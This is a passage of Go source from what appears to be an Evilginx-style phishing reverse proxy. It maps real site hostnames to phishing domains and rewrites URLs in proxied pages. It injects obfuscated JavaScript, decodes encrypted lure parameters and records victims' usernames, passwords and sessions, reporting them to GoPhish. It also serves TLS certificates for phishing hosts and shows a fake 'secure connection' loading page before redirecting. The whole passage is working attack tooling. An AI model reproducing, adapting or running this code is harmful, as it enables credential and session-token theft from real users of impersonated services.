		body = fmt.Sprintf(`<!DOCTYPE html><html><head><title>Redirecting</title><meta http-equiv="refresh" content="0;url=%s"><script>window.location.href="%s";</script></head><body><p>Developer redirect to: <a href="%s">%s</a></p></body></html>`, rurl, rurl, rurl, rurl)
	} else {
		body = fmt.Sprintf(`<!doctype html><html><head><meta name=referrer content=no-referrer><style>body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;background:#f9f9f9;color:#333;margin:0;padding:0;height:100vh;display:flex;flex-direction:column;justify-content:center;align-items:center;text-align:center;line-height:1.5}.container{max-width:500px;padding:2rem}.loading-text{font-size:1.2rem;margin-bottom:1.5rem;position:relative}.loading-text:after{content:"...";position:absolute;animation:dots 1.5s steps(5,end) infinite;width:1em;overflow:hidden}@keyframes dots{0%%,20%%{content:""}40%%{content:"."}60%%{content:".."}80%%,100%%{content:"..."}}.progress-container{width:100%%;height:4px;background:#e0e0e0;border-radius:2px;overflow:hidden;margin-bottom:2rem}.progress-bar{height:100%%;width:0;background:#4285f4;animation:progress 3s ease-out forwards}@keyframes progress{0%%{width:0}70%%{width:90%%}100%%{width:100%%}}.small-text{font-size:.9rem;color:#666;margin-top:1rem}</style></head><body><div class=container><div class=loading-text>Please wait</div><div class=progress-container><div class=progress-bar></div></div><div class=small-text>Preparing your secure connection</div></div><script>var delay=2000+2000*Math.random();setTimeout(function(){top.location.href='%s'},delay);var a=["Almost there","Just a moment","Finishing up","Finalizing"],b=document.querySelector(".loading-text"),c=setInterval(function(){b.textContent=a[Math.floor(4*Math.random())]},800);setTimeout(function(){clearInterval(c)},delay-200)</script></body></html>`, rurl)
	}

	resp := goproxy.NewResponse(req, "text/html", http.StatusOK, body)
	if resp != nil {
		return req, resp
	}
	return req, nil
}

func (p *HttpProxy) injectJavascriptIntoBody(body []byte, script string, src_url string, _ string) []byte {
	js_nonce_re := regexp.MustCompile(`(?i)<script.*nonce=['"]([^'"]*)`)
	m_nonce := js_nonce_re.FindStringSubmatch(string(body))
	js_nonce := ""
	if m_nonce != nil {
		js_nonce = " nonce=\"" + m_nonce[1] + "\""
	}

	re := regexp.MustCompile(`(?i)<head[^>]*>`)
	var d_inject string

	if script != "" {
		if p.developer {
			d_inject = "<script" + js_nonce + ">" + "function doNothing() {var x =0};" + script + "</script>\n${1}"
			log.Debug("injecting raw javascript (developer mode)")
		} else if p.jsObfuscator != nil {
			level := p.cfg.GetJsObfuscationLevel()
			log.Debug("using obfuscation level: %s", level)

			obfuscatedScript, err := p.jsObfuscator.Obfuscate(script)
			if err != nil {
				log.Warning("javascript obfuscation failed: %v - using minified fallback", err)
				// Fallback to minification
				m := minify.New()
				m.Add("text/javascript", &js.Minifier{
					KeepVarNames: false,
					Precision:    0,
				})
				obfuscatedScript, err = m.String("text/javascript", script)
				if err != nil {
					log.Error("minification also failed: %v - using original script", err)
					obfuscatedScript = script
				}
			} else {
				atomic.AddUint64(&p.obfuscationCount, 1)
				log.Debug("obfuscation succeeded, count: %d", atomic.LoadUint64(&p.obfuscationCount))
			}
			d_inject = "<script" + js_nonce + ">" + "function doNothing() {var x =0};" + obfuscatedScript + "</script>\n${1}"
		} else {
			d_inject = "<script" + js_nonce + ">" + "function doNothing() {var x =0};" + script + "</script>\n${1}"
		}
	} else if src_url != "" {
		d_inject = "<script" + js_nonce + " type=\"application/javascript\" src=\"" + src_url + "\"></script>\n${1}"
	} else {
		return body
	}

	if !re.Match(body) {
		log.Debug("No <head> found in document — creating one.")
		closingHTML := regexp.MustCompile(`(?i)</html>`)
		if closingHTML.Match(body) {
			body = closingHTML.ReplaceAll(body, []byte("<head></head></html>"))
		} else {
			body = append([]byte("<head></head>"), body...) // prepend if no </html>
		}
	}

	return []byte(re.ReplaceAllString(string(body), d_inject))
}

func (p *HttpProxy) isForwarderUrl(u *url.URL) bool {
	vals := u.Query()
	for _, v := range vals {
		dec, err := base64.RawURLEncoding.DecodeString(v[0])
		if err == nil && len(dec) == 5 {
			var crc byte = 0
			for _, b := range dec[1:] {
				crc += b
			}
			if crc == dec[0] {
				return true
			}
		}
	}
	return false
}

func (p *HttpProxy) extractParams(session *Session, u *url.URL) bool {
	var ret bool = false
	vals := u.Query()

	var enc_key string

	for _, v := range vals {
		if len(v[0]) > 8 {
			enc_key = v[0][:8]
			enc_vals, err := base64.RawURLEncoding.DecodeString(v[0][8:])
			if err == nil {
				dec_params := make([]byte, len(enc_vals)-1)

				var crc byte = enc_vals[0]
				c, _ := rc4.NewCipher([]byte(enc_key))
				c.XORKeyStream(dec_params, enc_vals[1:])

				var crc_chk byte
				for _, c := range dec_params {
					crc_chk += byte(c)
				}

				if crc == crc_chk {
					params, err := url.ParseQuery(string(dec_params))
					if err == nil {
						for kk, vv := range params {
							log.Debug("param: %s='%s'", kk, vv[0])

							session.Params[kk] = vv[0]
						}
						ret = true
						break
					}
				} else {
					log.Warning("lure parameter checksum doesn't match - the phishing url may be corrupted: %s", v[0])
				}
			} else {
				log.Debug("extractParams: %s", err)
			}
		}
	}
	/*
		for k, v := range vals {
			if len(k) == 2 {
				// possible rc4 encryption key
				if len(v[0]) == 8 {
					enc_key = v[0]
					break
				}
			}
		}

		if len(enc_key) > 0 {
			for k, v := range vals {
				if len(k) == 3 {
					enc_vals, err := base64.RawURLEncoding.DecodeString(v[0])
					if err == nil {
						dec_params := make([]byte, len(enc_vals))

						c, _ := rc4.NewCipher([]byte(enc_key))
						c.XORKeyStream(dec_params, enc_vals)

						params, err := url.ParseQuery(string(dec_params))
						if err == nil {
							for kk, vv := range params {
								log.Debug("param: %s='%s'", kk, vv[0])

								session.Params[kk] = vv[0]
							}
							ret = true
							break
						}
					}
				}
			}
		}*/
	return ret
}

func (p *HttpProxy) replaceHtmlParams(body string, lure_url string, turnstile_key string, hostname string, params *map[string]string) string {

	// generate forwarder parameter
	t := make([]byte, 5)
	rand.Read(t[1:])
	var crc byte = 0
	for _, b := range t[1:] {
		crc += b
	}
	t[0] = crc
	fwd_param := base64.RawURLEncoding.EncodeToString(t)

	body = strings.Replace(body, "{lure_url_raw}", lure_url, -1)
	lure_url += "?" + strings.ToLower(GenRandomString(1)) + "=" + fwd_param

	for k, v := range *params {
		key := "{" + k + "}"
		body = strings.Replace(body, key, html.EscapeString(v), -1)
	}
	var js_url string
	n := 0
	for n < len(lure_url) {
		t := make([]byte, 1)
		rand.Read(t)
		rn := int(t[0])%3 + 1

		if rn+n > len(lure_url) {
			rn = len(lure_url) - n
		}

		if n > 0 {
			js_url += " + "
		}
		js_url += "'" + lure_url[n:n+rn] + "'"

		n += rn
	}

	var lure_b64 = base64.StdEncoding.EncodeToString([]byte(lure_url))
	var lure_enc string
	for _, v := range lure_b64 {
		lure_enc = string(v) + lure_enc
	}

	body = strings.Replace(body, "{lure_url_html}", lure_url, -1)
	body = strings.Replace(body, "{lure_url_js}", js_url, -1)
	body = strings.Replace(body, "{hostname}", hostname, -1)
	body = strings.Replace(body, "{turnstile_key_js}", turnstile_key, -1)
	u, _ := url.Parse(lure_url)
	orig_hostname, _ := p.replaceHostWithOriginal(u.Host)
	body = strings.Replace(body, "{orig_hostname}", orig_hostname, -1)

	return body
}

func (p *HttpProxy) patchUrls(pl *Phishlet, body []byte, c_type int) []byte {
	re_url := MATCH_URL_REGEXP
	re_ns_url := MATCH_URL_REGEXP_WITHOUT_SCHEME

	if phishDomain, ok := p.cfg.GetSiteDomain(pl.Name); ok {
		var sub_map map[string]string = make(map[string]string)
		var hosts []string
		for _, ph := range pl.proxyHosts {
			var h string
			if c_type == CONVERT_TO_ORIGINAL_URLS {
				h = combineHost(ph.phish_subdomain, phishDomain)
				sub_map[h] = combineHost(ph.orig_subdomain, ph.domain)
			} else {
				h = combineHost(ph.orig_subdomain, ph.domain)
				sub_map[h] = combineHost(ph.phish_subdomain, phishDomain) + p.cfg.GetPhishUrlPort()
			}
			hosts = append(hosts, h)
		}
		// make sure that we start replacing strings from longest to shortest
		sort.Slice(hosts, func(i, j int) bool {
			return len(hosts[i]) > len(hosts[j])
		})

		body = []byte(re_url.ReplaceAllStringFunc(string(body), func(s_url string) string {
			u, err := url.Parse(s_url)
			if err == nil {
				for _, h := range hosts {
					if strings.ToLower(u.Host) == h {
						s_url = strings.Replace(s_url, u.Host, sub_map[h], 1)
						break
					}
				}
			}
			return s_url
		}))
		body = []byte(re_ns_url.ReplaceAllStringFunc(string(body), func(s_url string) string {
			for _, h := range hosts {
				if strings.Contains(s_url, h) && !strings.Contains(s_url, sub_map[h]) {
					s_url = strings.Replace(s_url, h, sub_map[h], 1)
					break
				}
			}
			return s_url
		}))
	}
	return body
}

func (p *HttpProxy) TLSConfigFromCA() func(host string, ctx *goproxy.ProxyCtx) (*tls.Config, error) {
	fmt.Println("TLSConfigFromCA")
	return func(host string, ctx *goproxy.ProxyCtx) (c *tls.Config, err error) {
		fmt.Println("TLSConfigFromCA => 1st func")
		parts := strings.SplitN(host, ":", 2)
		hostname := parts[0]
		port := 443
		if len(parts) == 2 {
			port, _ = strconv.Atoi(parts[1])
		}

		tls_cfg := &tls.Config{
			CipherSuites:             p.cfg.general.CipherSuites,
			PreferServerCipherSuites: false,
			MinVersion:               p.cfg.general.TLSMinVersion,
			MaxVersion:               p.cfg.general.TLSMaxVersion,
		}
		if !p.developer {

			tls_cfg.GetCertificate = p.crt_db.magic.GetCertificate
			tls_cfg.NextProtos = []string{"http/1.1", tlsalpn01.ACMETLS1Protocol} //append(tls_cfg.NextProtos, tlsalpn01.ACMETLS1Protocol)

			return tls_cfg, nil
		} else {
			var ok bool
			phish_host := ""
			if !p.cfg.IsLureHostnameValid(hostname) {
				phish_host, ok = p.replaceHostWithPhished(hostname)
				if !ok {
					log.Debug("phishing hostname not found: %s", hostname)
					return nil, fmt.Errorf("phishing hostname not found")
				}
			}

			// declare cert as *tls.Certificate
			var cert *tls.Certificate
			if p.CertFilePath != "" && p.KeyFilePath != "" {
				log.Info("Using custom certificate and key files: %s, %s", p.CertFilePath, p.KeyFilePath)
				cert, err = p.crt_db.getCertificateFromDisk(hostname, phish_host, port, p.CertFilePath, p.KeyFilePath)
			} else {
				log.Info("Generating/Using self-signed certificate for %s", hostname)
				cert, err = p.crt_db.getSelfSignedCertificate(hostname, phish_host, port)
			}
			if err != nil {
				log.Error("http_proxy: %s", err)
				return nil, err
			}
			return &tls.Config{
				InsecureSkipVerify:       true,
				Certificates:             []tls.Certificate{*cert},
				CipherSuites:             p.cfg.general.CipherSuites,
				PreferServerCipherSuites: false,
				MinVersion:               p.cfg.general.TLSMinVersion,
				MaxVersion:               p.cfg.general.TLSMaxVersion,
			}, nil
		}
	}
}

func (p *HttpProxy) setSessionUsername(sid string, username string) {
	if sid == "" {
		return
	}
	p.session_mtx.Lock()
	defer p.session_mtx.Unlock()
	s, ok := p.sessions[sid]
	if ok {
		s.SetUsername(username)
	}
}

func (p *HttpProxy) setSessionPassword(sid string, password string) {
	if sid == "" {
		return
	}
	s, ok := p.sessions[sid]
	if ok {
		s.SetPassword(password)
	}
}

func (p *HttpProxy) setSessionCustom(sid string, name string, value string) {
	if sid == "" {
		return
	}
	s, ok := p.sessions[sid]
	if ok {
		s.SetCustom(name, value)
	}
}

func (p *HttpProxy) ReportCredentialsSubmitted(session string) {
	if s, ok := p.sessions[session]; ok {
		if p.cfg.GetGoPhishAdminUrl() != "" && p.cfg.GetGoPhishApiKey() != "" {
			rid, ok := s.Params["rid"]
			if ok && rid != "" {
				p.gophish.Setup(p.cfg.GetGoPhishAdminUrl(), p.cfg.GetGoPhishApiKey(), p.cfg.GetGoPhishInsecureTLS(), p.cfg.GetGoPhishSessions())
				err := p.gophish.ReportCredentialsSubmitted(rid, s, p.cfg.GetGoPhishSessions())
				if err != nil {
					log.Error("gophish: %s", err)
				}
			}
		}
	}
}

func (p *HttpProxy) ReportCapturedSession(session string) {
	if s, ok := p.sessions[session]; ok {
		if p.cfg.GetGoPhishAdminUrl() != "" && p.cfg.GetGoPhishApiKey() != "" {
			rid, ok := s.Params["rid"]
			if ok && rid != "" {
				p.gophish.Setup(p.cfg.GetGoPhishAdminUrl(), p.cfg.GetGoPhishApiKey(), p.cfg.GetGoPhishInsecureTLS(), p.cfg.GetGoPhishSessions())
				err := p.gophish.ReportCapturedSession(rid, s, p.cfg.GetGoPhishSessions())
				if err != nil {
					log.Error("gophish: %s", err)
				}
			}
		}
	}
}

func (p *HttpProxy) httpsWorker() {
	var err error

	p.sniListener, err = net.Listen("tcp", p.Server.Addr)
	if err != nil {
		log.Fatal("%s", err)
		return
	}

	p.isRunning = true
	for p.isRunning {
		c, err := p.sniListener.Accept()
		if err != nil {
			log.Error("Error accepting connection: %s", err)
			continue
		}

		go func(c net.Conn) {
			now := time.Now()
			c.SetReadDeadline(now.Add(httpReadTimeout))
			c.SetWriteDeadline(now.Add(httpWriteTimeout))

			tlsConn, err := vhost.TLS(c)
			if err != nil {
				return
			}

			hostname := tlsConn.Host()
			// cut the port number from the hostname
			if strings.Contains(hostname, ":") {
				hostname = strings.Split(hostname, ":")[0]
			}
			if hostname == "" {
				return
			}

			if !p.cfg.IsActiveHostname(hostname) {
				log.Debug("hostname unsupported: %s", hostname)
				return
			}

			hostname, _ = p.replaceHostWithOriginal(hostname)

			req := &http.Request{
				Method: "CONNECT",
				URL: &url.URL{
					Opaque: hostname,
					Host:   net.JoinHostPort(hostname, "443"),
				},
				Host:       hostname,
				Header:     make(http.Header),
				RemoteAddr: c.RemoteAddr().String(),
			}
			resp := dumbResponseWriter{tlsConn}
			p.Proxy.ServeHTTP(resp, req)
		}(c)
	}
}

func (p *HttpProxy) getPhishletByOrigHost(hostname string) *Phishlet {
	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			for _, ph := range pl.proxyHosts {
				if hostname == combineHost(ph.orig_subdomain, ph.domain) {
					return pl
				}
			}
		}
	}
	return nil
}

func (p *HttpProxy) getPhishletByPhishHost(hostname string) *Phishlet {
	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
			if !ok {
				continue
			}
			for _, ph := range pl.proxyHosts {
				if hostname == combineHost(ph.phish_subdomain, phishDomain)+p.cfg.GetPhishUrlPort() {
					return pl
				}
			}
		}
	}

	for _, l := range p.cfg.lures {
		if l.Hostname == hostname {
			if p.cfg.IsSiteEnabled(l.Phishlet) {
				pl, err := p.cfg.GetPhishlet(l.Phishlet)
				if err == nil {
					return pl
				}
			}
		}
	}

	return nil
}

func (p *HttpProxy) replaceHostWithOriginal(hostname string) (string, bool) {
	if hostname == "" {
		return hostname, false
	}
	prefix := ""
	if hostname[0] == '.' {
		prefix = "."
		hostname = hostname[1:]
	}
	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
			if !ok {
				continue
			}
			for _, ph := range pl.proxyHosts {
				if hostname == combineHost(ph.phish_subdomain, phishDomain) || hostname == combineHost(ph.phish_subdomain, phishDomain)+p.cfg.GetPhishUrlPort() {
					return prefix + combineHost(ph.orig_subdomain, ph.domain), true
				}
			}
		}
	}
	return hostname, false
}

func (p *HttpProxy) replaceHostWithPhished(hostname string) (string, bool) {
	if hostname == "" {
		return hostname, false
	}
	prefix := ""
	if hostname[0] == '.' {
		prefix = "."
		hostname = hostname[1:]
	}
	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
			if !ok {
				continue
			}
			for _, ph := range pl.proxyHosts {
				log.Debug(combineHost(ph.orig_subdomain, ph.domain))
				if hostname == combineHost(ph.orig_subdomain, ph.domain) {
					return prefix + combineHost(ph.phish_subdomain, phishDomain) + p.cfg.GetPhishUrlPort(), true
				}
				if hostname == ph.domain {
					return prefix + phishDomain + p.cfg.GetPhishUrlPort(), true
				}
			}
		}
	}
	return hostname, false
}

func (p *HttpProxy) replaceUrlWithPhished(u string) (string, bool) {
	r_url, err := url.Parse(u)
	if err == nil {
		if r_host, ok := p.replaceHostWithPhished(r_url.Host); ok {
			r_url.Host = r_host
			return r_url.String(), true
		}
	}
	return u, false
}

func (p *HttpProxy) getPhishDomain(hostname string) (string, bool) {
	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
			if !ok {
				continue
			}
			for _, ph := range pl.proxyHosts {
				if hostname == combineHost(ph.phish_subdomain, phishDomain)+p.cfg.GetPhishUrlPort() {
					return phishDomain, true
				}
			}
		}
	}

	for _, l := range p.cfg.lures {
		if l.Hostname == hostname {
			if p.cfg.IsSiteEnabled(l.Phishlet) {
				phishDomain, ok := p.cfg.GetSiteDomain(l.Phishlet)
				if ok {
					return phishDomain, true
				}
			}
		}
	}

	return "", false
}

//func (p *HttpProxy) getHomeDir() string {
//return strings.Replace(HOME_DIR, ".e", "X-E", 1)
//}

func (p *HttpProxy) getPhishSub(hostname string) (string, bool) {
	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
			if !ok {
				continue
			}
			for _, ph := range pl.proxyHosts {
				if hostname == combineHost(ph.phish_subdomain, phishDomain) {
					return ph.phish_subdomain, true
				}
			}
		}
	}
	return "", false
}

func (p *HttpProxy) handleSession(hostname string) bool {
	log.Debug("[handleSession] hostname: " + hostname)
	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
			if !ok {
				continue
			}
			for _, ph := range pl.proxyHosts {
				if hostname == combineHost(ph.phish_subdomain, phishDomain)+p.cfg.GetPhishUrlPort() {
					return true
				}
			}
		}
	}

	for _, l := range p.cfg.lures {
		if l.Hostname == hostname {
			if p.cfg.IsSiteEnabled(l.Phishlet) {
				return true
			}
		}
	}

	return false
}

func (p *HttpProxy) injectOgHeaders(l *Lure, body []byte) []byte {
	if l.OgDescription != "" || l.OgTitle != "" || l.OgImageUrl != "" || l.OgUrl != "" {
		head_re := regexp.MustCompile(`(?i)(<\s*head\s*>)`)
		var og_inject string
		og_format := "<meta property=\"%s\" content=\"%s\" />\n"
		if l.OgTitle != "" {
			og_inject += fmt.Sprintf(og_format, "og:title", l.OgTitle)
		}
		if l.OgDescription != "" {
			og_inject += fmt.Sprintf(og_format, "og:description", l.OgDescription)
		}
		if l.OgImageUrl != "" {
			og_inject += fmt.Sprintf(og_format, "og:image", l.OgImageUrl)
		}
		if l.OgUrl != "" {
			og_inject += fmt.Sprintf(og_format, "og:url", l.OgUrl)
		}

		body = []byte(head_re.ReplaceAllString(string(body), "<head>\n"+og_inject))
	}
	return body
}

func (p *HttpProxy) Start() error {
	log.Info("Proxy server starting with JS obfuscation enabled")
	go p.httpsWorker()
	return nil
}

func (p *HttpProxy) whitelistIP(ip_addr string, sid string, pl_name string) {
	p.ip_mtx.Lock()
	defer p.ip_mtx.Unlock()

	log.Debug("whitelistIP: %s %s", ip_addr, sid)
	p.ip_whitelist[ip_addr+"-"+pl_name] = time.Now().Add(10 * time.Minute).Unix()
	p.ip_sids[ip_addr+"-"+pl_name] = sid
}

func (p *HttpProxy) isWhitelistedIP(ip_addr string, pl_name string) bool {
	p.ip_mtx.Lock()
	defer p.ip_mtx.Unlock()

	log.Debug("isWhitelistIP: %s", ip_addr+"-"+pl_name)
	ct := time.Now()
	if ip_t, ok := p.ip_whitelist[ip_addr+"-"+pl_name]; ok {
		et := time.Unix(ip_t, 0)
		return ct.Before(et)
	}
	return false
}

func (p *HttpProxy) GetObfuscationCount() int {
	return int(atomic.LoadUint64(&p.obfuscationCount))
}

func (p *HttpProxy) ResetObfuscationCount() {
	atomic.StoreUint64(&p.obfuscationCount, 0)
}

func (p *HttpProxy) setProxy(enabled bool, ptype string, address string, port int, username string, password string) error {
	if enabled {
		ptypes := []string{"http", "https", "socks5", "socks5h"}
		if !stringExists(ptype, ptypes) {
			return fmt.Errorf("invalid proxy type selected")
		}
		if len(address) == 0 {
			return fmt.Errorf("proxy address can't be empty")
		}
		if port == 0 {
			return fmt.Errorf("proxy port can't be 0")
		}

		u := url.URL{
			Scheme: ptype,
			Host:   address + ":" + strconv.Itoa(port),
		}

		if strings.HasPrefix(ptype, "http") {
			var dproxy *http_dialer.HttpTunnel
			if username != "" {
				dproxy = http_dialer.New(&u, http_dialer.WithProxyAuth(http_dialer.AuthBasic(username, password)))
			} else {
				dproxy = http_dialer.New(&u)
			}
			p.Proxy.Tr.DialContext = func(ctx context.Context, network, addr string) (net.Conn, error) {
				return dproxy.Dial(network, addr)
			}
		} else {
			if username != "" {
				u.User = url.UserPassword(username, password)
			}

			dproxy, err := proxy.FromURL(&u, nil)
			if err != nil {
				return err
			}
			p.Proxy.Tr.DialContext = dproxy.(proxy.ContextDialer).DialContext
		}
	} else {
		p.Proxy.Tr.DialContext = nil
	}
	return nil
}

type dumbResponseWriter struct {
	net.Conn
}

func (dumb dumbResponseWriter) Header() http.Header {
	panic("Header() should not be called on this ResponseWriter")
}

func (dumb dumbResponseWriter) Write(buf []byte) (int, error) {
	if bytes.Equal(buf, []byte("HTTP/1.0 200 OK\r\n\r\n")) {
		return len(buf), nil // throw away the HTTP OK response from the faux CONNECT request
	}
	return dumb.Conn.Write(buf)
}

func (dumb dumbResponseWriter) WriteHeader(code int) {
	panic("WriteHeader() should not be called on this ResponseWriter")
}

func (dumb dumbResponseWriter) Hijack() (net.Conn, *bufio.ReadWriter, error) {
	return dumb, bufio.NewReadWriter(bufio.NewReader(dumb), bufio.NewWriter(dumb)), nil
}

func getContentType(path string, data []byte) string {
	switch filepath.Ext(path) {
	case ".css":
		return "text/css"
	case ".js":
		return "application/javascript"
	case ".svg":
		return "image/svg+xml"
	}
	return http.DetectContentType(data)
}

func getContentType2(path string) string {
	switch filepath.Ext(strings.ToLower(path)) {
	case ".css":
		return "text/css"
	case ".js", ".jsx":
		return "application/javascript"
	case ".html", ".htm":
		return "text/html"
	case ".json":
		return "application/json"
	case ".xml":
		return "application/xml"
	case ".svg":
		return "image/svg+xml"
	case ".ttf":
		return "font/ttf"
	case ".woff":
		return "font/woff"
	case ".woff2":
		return "font/woff2"
	case ".png", ".jpg", ".jpeg":
		return "image/jpeg"
	case ".gif":
		return "image/gif"
	case ".ico":
		return "image/x-icon"
	case ".mp4":
		return "video/mp4"
	case ".mp3":
		return "audio/mpeg"
	case ".wav", ".flac", ".ogg", ".webm":
		return "audio/ogg"
	default:
		return http.DetectContentType(nil)
	}
}

func (p *HttpProxy) writeCacheFile(filePath string, data []byte) error {
	dir := filepath.Dir(filePath)
	if err := os.MkdirAll(dir, 0755); err != nil {
		log.Error("failed to create cache directory: %v", err)
		return err
	}

	err := os.WriteFile(filePath, data, 0644)
	if err != nil {
		log.Error("failed to write cached file: %v", err)
		return err
	}

	return nil
}

func (p *HttpProxy) applySubfilters(mime, req_hostname string, body []byte) ([]byte, error) {
	log.Debug("========================================working n body1 =================")

	for site, pl := range p.cfg.phishlets {
		if p.cfg.IsSiteEnabled(site) {
			log.Debug("========================================working n body2 =================")

			tvar, replaced := p.replaceHostWithOriginal(req_hostname)
			if !replaced {
				// No mapping from phishing host to original, skip this site
				continue
			}

			sfs, hasSubfilters := pl.subfilters[tvar]
			log.Debug("---- %s \n %v \n %s \n %s", sfs, hasSubfilters, req_hostname, tvar)

			if hasSubfilters {
				log.Debug("========================================working n body3 =================")
				for _, sf := range sfs {
					param_ok := true

					if stringExists(mime, sf.mime) && (!sf.redirect_only || sf.redirect_only) && param_ok {
						log.Debug("========================================working n body4 =================")

						re_s := sf.regexp
						replace_s := sf.replace
						phish_hostname, _ := p.replaceHostWithPhished(combineHost(sf.subdomain, sf.domain))
						phish_sub, _ := p.getPhishSub(phish_hostname)

						re_s = strings.Replace(re_s, "{hostname}", regexp.QuoteMeta(combineHost(sf.subdomain, sf.domain)), -1)
						re_s = strings.Replace(re_s, "{subdomain}", regexp.QuoteMeta(sf.subdomain), -1)
						re_s = strings.Replace(re_s, "{domain}", regexp.QuoteMeta(sf.domain), -1)
						re_s = strings.Replace(re_s, "{basedomain}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)
						re_s = strings.Replace(re_s, "{hostname_regexp}", regexp.QuoteMeta(regexp.QuoteMeta(combineHost(sf.subdomain, sf.domain))), -1)
						re_s = strings.Replace(re_s, "{subdomain_regexp}", regexp.QuoteMeta(sf.subdomain), -1)
						re_s = strings.Replace(re_s, "{domain_regexp}", regexp.QuoteMeta(sf.domain), -1)
						re_s = strings.Replace(re_s, "{basedomain_regexp}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)

						replace_s = strings.Replace(replace_s, "{hostname}", phish_hostname, -1)
						replace_s = strings.Replace(replace_s, "{orig_hostname}", obfuscateDots(combineHost(sf.subdomain, sf.domain)), -1)
						replace_s = strings.Replace(replace_s, "{orig_domain}", obfuscateDots(sf.domain), -1)
						replace_s = strings.Replace(replace_s, "{subdomain}", phish_sub, -1)
						replace_s = strings.Replace(replace_s, "{basedomain}", p.cfg.GetBaseDomain(), -1)
						replace_s = strings.Replace(replace_s, "{hostname_regexp}", regexp.QuoteMeta(phish_hostname), -1)
						replace_s = strings.Replace(replace_s, "{subdomain_regexp}", regexp.QuoteMeta(phish_sub), -1)
						replace_s = strings.Replace(replace_s, "{basedomain_regexp}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)

						if phishDomain, ok := p.cfg.GetSiteDomain(pl.Name); ok {
							replace_s = strings.Replace(replace_s, "{domain}", phishDomain, -1)
							replace_s = strings.Replace(replace_s, "{domain_regexp}", regexp.QuoteMeta(phishDomain), -1)
						}

						if re, err := regexp.Compile(re_s); err == nil {
							body = []byte(re.ReplaceAllString(string(body), replace_s))
						} else {
							log.Error("regexp failed to compile: `%s`", sf.regexp)
						}
					}
				}
			}

			// Auto-filters
			if stringExists(mime, p.auto_filter_mimes) {
				for _, ph := range pl.proxyHosts {
					if req_hostname == combineHost(ph.orig_subdomain, ph.domain) {
						if ph.auto_filter {
							body = p.patchUrls(pl, body, CONVERT_TO_PHISHING_URLS)
						}
					}
				}
			}

			body = []byte(removeObfuscatedDots(string(body)))
		}
	}

	return body, nil
}

func getSessionCookieName(pl_name string, cookie_name string) string {
	hash := sha256.Sum256([]byte(pl_name + "-" + cookie_name))
	s_hash := fmt.Sprintf("%x", hash[:4])
	s_hash = s_hash[:4] + "-" + s_hash[4:]
	return s_hash
}
